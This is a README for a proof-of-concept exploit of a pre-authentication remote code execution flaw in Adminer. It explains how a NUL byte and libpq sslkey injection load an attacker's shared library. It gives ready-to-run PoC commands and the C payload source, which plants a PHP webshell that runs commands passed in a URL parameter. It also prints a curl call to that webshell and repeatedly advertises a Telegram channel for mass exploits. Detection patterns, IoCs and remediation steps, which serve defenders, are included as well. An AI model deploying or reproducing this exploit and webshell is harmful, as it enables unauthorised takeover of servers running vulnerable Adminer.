# 💥 Adminer GHSA-ppcf-545x-q33p — Pre-Auth RCE PoC

### Unauthenticated code execution through a single NUL byte in Adminer's login page

![Advisory](https://img.shields.io/badge/Advisory-GHSA--ppcf--545x--q33p-blue?style=for-the-badge)
![Severity](https://img.shields.io/badge/Severity-Critical-red?style=for-the-badge)
![CVSS](https://img.shields.io/badge/CVSS-9.8-critical?style=for-the-badge)
![Affected](https://img.shields.io/badge/Affected-%3C%3D%206.3.3-orange?style=for-the-badge)
![Fixed](https://img.shields.io/badge/Fixed-6.3.4-success?style=for-the-badge)
[![Telegram Channel](https://img.shields.io/badge/Telegram_Channel-@ratploit-26A5E4?style=for-the-badge&logo=telegram&logoColor=white)](https://t.me/ratploit)

> A clean, standalone proof of concept for **GHSA-ppcf-545x-q33p**, a critical pre-auth RCE in Adminer caused by a NUL byte in the PDO PostgreSQL database name combined with libpq option injection.

> 📢 **For this and similar vulnerability exploits, join my Telegram channel:** [**@ratploit**](https://t.me/ratploit)

---

## 📚 Table of Contents

- [Overview](#-overview)
- [Vulnerability Card](#-vulnerability-card)
- [Affected Versions](#-affected-versions)
- [Root Cause](#-root-cause)
- [Exploit Chain](#-exploit-chain)
- [Repository Contents](#-repository-contents)
- [Requirements](#-requirements)
- [Quick Start](#-quick-start)
- [Usage](#-usage)
- [Example Output](#-example-output)
- [How It Works](#-how-it-works)
- [Payload](#-payload)
- [Target Artifacts](#-target-artifacts)
- [Detection and IoCs](#-detection-and-iocs)
- [Remediation](#-remediation)
- [References and Credits](#-references-and-credits)
- [Stay Updated](#-stay-updated)
- [Disclaimer](#-disclaimer)

---

## 🧠 Overview

Adminer is a popular single-file PHP database management tool. When a visitor submits the login form, Adminer connects to the database server **before checking the password**.

The PDO PostgreSQL driver builds a libpq DSN from the `db` parameter but does not reject a NUL byte (`%00`). When PDO truncates the DSN at the NUL byte, the closing quote is lost and the attacker-controlled `username` field is parsed by libpq as **connection options**.

Using `sslkey=/proc/self/fd/<N>:k`, the attacker makes OpenSSL load a shared library uploaded in the same HTTP request body. Its constructor executes as the web server user.

**TL;DR:**

```text
db=a%00  +  username=... sslkey=/proc/self/fd/<N>:k  +  POST body: lib.so  =  RCE
```

---

## 📋 Vulnerability Card

| Field | Value |
|---|---|
| **Advisory** | [GHSA-ppcf-545x-q33p](https://github.com/vrana/adminer/security/advisories/GHSA-ppcf-545x-q33p) |
| **CVE** | None (no CVE assigned at publication) |
| **Type** | Pre-Auth Remote Code Execution (RCE) |
| **CVSS v3.1** | **9.8 Critical** (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`) |
| **CWE** | CWE-88, CWE-158 |
| **Affected** | Adminer `<= 6.3.3` (including 5.x) |
| **Fixed** | Adminer `6.3.4` |
| **Required Extension** | `pdo_pgsql` |
| **Authentication** | None (pre-auth) |
| **User Interaction** | None |
| **Reporter** | [thecasual](https://github.com/thecasual) |
| **Maintainer** | Jakub Vrána ([vrana](https://github.com/vrana)) |

---

## 🎯 Affected Versions

| Environment | Affected Versions | Safe Version |
|---|---|---|
| Composer (`vrana/adminer`) | `<= 6.3.3` | `6.3.4` |
| Standalone `adminer-*.php` | `<= 6.3.3` | `6.3.4` |
| Official Docker image (`adminer`) | `6.3.2`, `latest`, `6`, `standalone`, `fastcgi` pulled before Dec 27, 2026; `linux/arm/v6` running `6.3.0` | `6.3.4` |
| `5.x` Docker images | `5`, `5.5.1`, `5-fastcgi` | No fixed 5.x release; upgrade to `6.3.4` |

### Exploitability Conditions

- ✅ Adminer `6.3.3` or older
- ✅ `pdo_pgsql` loaded in PHP
- ✅ The web server can make **outbound connections** to an attacker-chosen host
- ✅ PHP's temporary directory is not mounted `noexec`
- ✅ OpenSSL 3.x with engine support
- ✅ The `pgsql` driver is available on the login page

> The database being managed does **not** have to be PostgreSQL. If `pdo_pgsql` is loaded, a MySQL-backed Adminer instance can still be exploited.

---

## 🔬 Root Cause

### 1. Connection happens before password verification

In `auth.inc.php`, Adminer connects as soon as `username` is present:

```php
if (isset($_GET["username"]) && is_string(get_password())) {
    check_invalid_login($permanent);
    $credentials = adminer()->credentials();
    $connection = Driver::connect($credentials[0], $credentials[1], $credentials[2]);
}
```

No valid database credentials are needed.

### 2. PDO PostgreSQL does not reject NUL bytes

`PdoDb::attach()` escapes quotes and backslashes in the database name, but not NUL bytes. With `db=a%00`, the DSN is truncated at the NUL and the closing quote disappears. `pdo_pgsql` then appends `user='...'` and `password='...'`, which libpq reads as part of the `dbname` value and then as **connection options**.

### 3. `sslkey` loads an OpenSSL engine

The attacker puts libpq options in the `username` field:

```text
sslmode=require sslcert=/etc/ssl/certs/ca-certificates.crt sslkey=/proc/self/fd/6:k application_name=z
```

With `sslkey=/path:k`, libpq asks OpenSSL to load an engine. OpenSSL 3.x treats a name starting with `/` as a shared library path and runs its constructor on load.

### 4. The library comes from the same request body

PHP spools request bodies larger than 16 KB to an open temporary file. That file is visible as `/proc/self/fd/<N>` for the lifetime of the request. The attacker sends the compiled `.so` as the POST body and probes common FD numbers (`3..16`).

- Wrong FD: `could not load SSL engine "/proc/self/fd/<N>"`
- Correct FD: `could not bind to the requested symbol name` → constructor executes
- The payload also sleeps for 1 second, giving a timing side channel.

---

## ⚙️ Exploit Chain

```text
Attacker                                              Adminer
   |                                                     |
   |-- GET / ------------------------------------------->|
   |<-- login form + CSRF token -------------------------|
   |                                                     |
   |-- POST / (auth[driver]=pgsql,                       |
   |           auth[server]=attacker:2222,               |
   |           auth[username]=sslmode=require            |
   |             sslkey=/proc/self/fd/6:k                |
   |           auth[db]=a) ------------------------------>|
   |                                                     |
   |-- POST /?pgsql=attacker:2222&username=...           |
   |        &db=a%00&ext=pdo  [body: lib.so] ------------>|
   |                                                     |
   |         pdo_pgsql -> libpq -> OpenSSL               |
   |         /proc/self/fd/6 -> dlopen(lib.so)           |
   |         constructor() -> writes adminer_poc.php     |
   |<-- "could not bind to the requested symbol name" ---|
   |                                                     |
   |-- GET /adminer_poc.php?c=id ----------------------->|
   |<-- ADMINER_POC_OK + command output -----------------|
```

---

## 🗂️ Repository Contents

```text
.
├── README.md      # This document
├── poc.py         # Standalone single-file PoC (embedded payload)
├── LICENSE        # MIT
└── .gitignore
```

> The repository is intentionally **single-file**: the payload shared library is embedded in `poc.py` as a zlib-compressed base64 blob. No external `lib.so` or compiler is needed to run the PoC.

---

## 📦 Requirements

### Attacker Side

- Python 3
- [`requests`](https://pypi.org/project/requests/)
- Network access to the target
- A way for the target to reach the attacker:
  - the built-in fake PostgreSQL server (`--advertise`), **or**
  - an external TCP endpoint that starts its response with `S` (`--server`)

### Target Side

- Adminer `<= 6.3.3`
- `pdo_pgsql`
- OpenSSL 3.x with engine support
- Outbound network access
- A writable, executable PHP temp directory

---

## 🚀 Quick Start

### 1. Run the PoC

#### Option A — Built-in fake PostgreSQL server

Use this when the target can connect back to your machine:

```bash
python3 poc.py https://target.example/adminer.php \
    --advertise YOUR_PUBLIC_IP:5432 \
    --listen 0.0.0.0:5432
```

The script starts a minimal TCP server that answers libpq's `SSLRequest` with `S` and keeps the connection alive while OpenSSL loads the payload.

#### Option B — External "S-first" endpoint

No local listener is needed:

```bash
python3 poc.py https://target.example/adminer.php --server gitee.com:2222
```

Any TCP service whose first byte is `S` works. For example, an SSH server sends `SSH-2.0-...`, and libpq accepts the first `S` as "SSL supported". This makes `host:port` combinations such as `gitee.com:2222` usable as a fake PostgreSQL endpoint without operating your own server.

---

## 🛠️ Usage

```text
usage: poc.py [-h] (--server SERVER | --advertise ADVERTISE)
              [--listen LISTEN] [--payload PAYLOAD] [--timeout TIMEOUT]
              url
```

| Argument | Description |
|---|---|
| `url` | Adminer URL (e.g. `https://target.example/adminer.php`) |
| `--server HOST:PORT` | External host:port the target connects to (must send `S` first) |
| `--advertise HOST:PORT` | Start the built-in fake server and give this address to the target |
| `--listen HOST:PORT` | Listen address for the built-in server (default: `0.0.0.0:5432`) |
| `--payload PATH` | Optional external payload shared library (default: embedded `lib.so`) |
| `--timeout SECONDS` | HTTP timeout (default: `12`) |

---

## 📋 Example Output

```text
[*] Target: https://target.example/adminer.php
[*] Fake DB server given to target: gitee.com:2222
[*] Trying file descriptor candidates: [6, 5, 11, 15, 7, 8, 9, 10, 12, 13, 14, 16, 4, 3]
[+] Engine loaded with fd=6 (2.98s)
[+] RCE confirmed via https://target.example/adminer_poc.php?c=id

ADMINER_POC_OK
uid=100(adminer) gid=101(adminer) groups=101(adminer)
```

---

## 🔍 How It Works

1. `poc.py` fetches the Adminer login page and extracts the CSRF `token`.
2. For each candidate file descriptor (`6, 5, 11, 15, ...`):
   - It builds the malicious `username` string containing `sslkey=/proc/self/fd/<fd>:k`.
   - It submits the login form with `auth[driver]=pgsql` and the fake DB server address.
   - It sends a second POST to `?pgsql=...&username=...&db=a%00&ext=pdo` with `lib.so` as the raw body.
3. If the response contains `could not bind to the requested symbol name`, the shared library was loaded.
4. The script verifies code execution by requesting `/adminer_poc.php?c=id` and checking for the `ADMINER_POC_OK` marker.
5. On success, the PoC prints the command output and exits with code `0`.

---

## 🧬 Payload

The payload is a small Linux x86_64 shared library embedded directly in [`poc.py`](poc.py) as a zlib-compressed base64 blob (`LIB_B64`). It is decompressed at runtime and sent as the HTTP POST body, so no separate `lib.so` file is required.

Equivalent C source:

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
static void adminer_poc_ctor(void) {
    FILE *f = fopen("adminer_poc.php", "w");
    if (f) {
        fputs("<?php echo \"ADMINER_POC_OK\\n\"; "
              "if (isset($_GET['c'])) { passthru($_GET['c']); } ?>", f);
        fclose(f);
    }

    system("id > adminer_poc_id.txt 2>/dev/null; "
           "pwd > adminer_poc_pwd.txt 2>/dev/null");
    sleep(1);
}

const char adminer_poc_pad[65536] = {1};
```

The constructor:

1. Writes `adminer_poc.php` into the current working directory.
2. Writes `id` and `pwd` output to `adminer_poc_id.txt` and `adminer_poc_pwd.txt`.
3. Calls `sleep(1)` so the exploit can also be detected via response time.
4. Includes 64 KB of padding so the request body exceeds PHP's 16 KB temp-file threshold.

To use a custom shared library instead of the embedded one:

```bash
python3 poc.py https://target.example/adminer.php --server gitee.com:2222 --payload ./custom.so
```

---

## 🧹 Target Artifacts

After a successful run, the following files are created in Adminer's working directory:

```text
adminer_poc.php
adminer_poc_id.txt
adminer_poc_pwd.txt
```

Cleanup command through the webshell:

```bash
curl 'https://target.example/adminer_poc.php?c=rm%20-f%20adminer_poc.php%20adminer_poc_id.txt%20adminer_poc_pwd.txt'
```

---

## 🕵️ Detection and IoCs

### Access Log Patterns

```text
db=...%00
username=...sslkey=/proc/self/fd/...
```

### Grep Commands

```bash
grep -E 'db=[^ &]*%00' /var/log/nginx/access.log* /var/log/apache2/access.log* 2>/dev/null
grep -iE 'sslkey(=|%3D)' /var/log/nginx/access.log* /var/log/apache2/access.log* 2>/dev/null
```

### Error Messages

```text
could not load SSL engine "/proc/self/fd/..."
could not bind to the requested symbol name
```

### Filesystem Artifacts

```text
adminer_poc.php
adminer_poc_id.txt
adminer_poc_pwd.txt
```

### Network Indicators

- Outbound PostgreSQL-looking connections from the Adminer host to unexpected hosts/ports
- `application/octet-stream` POST requests larger than 16 KB
- Repeated requests using different `/proc/self/fd/<N>` values

---

## 🛠️ Remediation

### 1. Upgrade to Adminer 6.3.4 or later

```bash
# Standalone
wget https://github.com/vrana/adminer/releases/download/v6.3.4/adminer-6.3.4.php

# Docker
docker pull adminer:6.3.4
docker rm -f adminer
docker run -d --name adminer -p 8080:8080 adminer:6.3.4
```

### 2. Official Fix

The fix rejects NUL bytes in `PdoDb::dsn()`:

```diff
 function dsn(string $dsn, string $username, string $password, array $options = array(), string $class = 'PDO'): string {
+    if (strpos($dsn, "\0") !== false) {
+        return lang('Invalid credentials.'); // PDO cuts the DSN at NUL so the closing quote would be lost
+    }
```

### 3. Interim Mitigations

- Put HTTP Basic Auth, SSO, or a VPN in front of Adminer.
- Reject requests containing `%00` in the query string.
- Remove `pdo_pgsql` if you do not manage PostgreSQL through Adminer.
- Restrict outbound traffic from the web server to known database hosts.
- Mount PHP's temp directory with `noexec`.

> The `login-ip` plugin alone is not sufficient: the advisory shows code execution still works when only `127.0.0.1` is allowed.

---

## 📢 Stay Updated

Enjoying this PoC? I publish proof-of-concept exploits, mass exploits, and CVE tracking for newly released vulnerabilities.

**👉 Join my Telegram channel for this and similar exploits: [@ratploit](https://t.me/ratploit)**

[![Telegram Channel](https://img.shields.io/badge/Telegram_Channel-@ratploit-26A5E4?style=for-the-badge&logo=telegram&logoColor=white)](https://t.me/ratploit)

* Personal Telegram: [@uxmeix](https://t.me/uxmeix)

---

## 🔗 References and Credits

- [GitHub Advisory — GHSA-ppcf-545x-q33p](https://github.com/vrana/adminer/security/advisories/GHSA-ppcf-545x-q33p)
- [Adminer Releases](https://github.com/vrana/adminer/releases)
- Reporter: **thecasual**
- Maintainer: **Jakub Vrána**

---

## ⚠️ Disclaimer

This proof of concept is provided for **authorized security testing and educational purposes only**. Use it only against systems you own or have explicit permission to test. The author is not responsible for any misuse or damage.

---

<div align="center">

**⭐ If this PoC helped you, consider giving the repository a star!**


📢 **More exploits & PoCs on Telegram: [@ratploit](https://t.me/ratploit)**

</div>
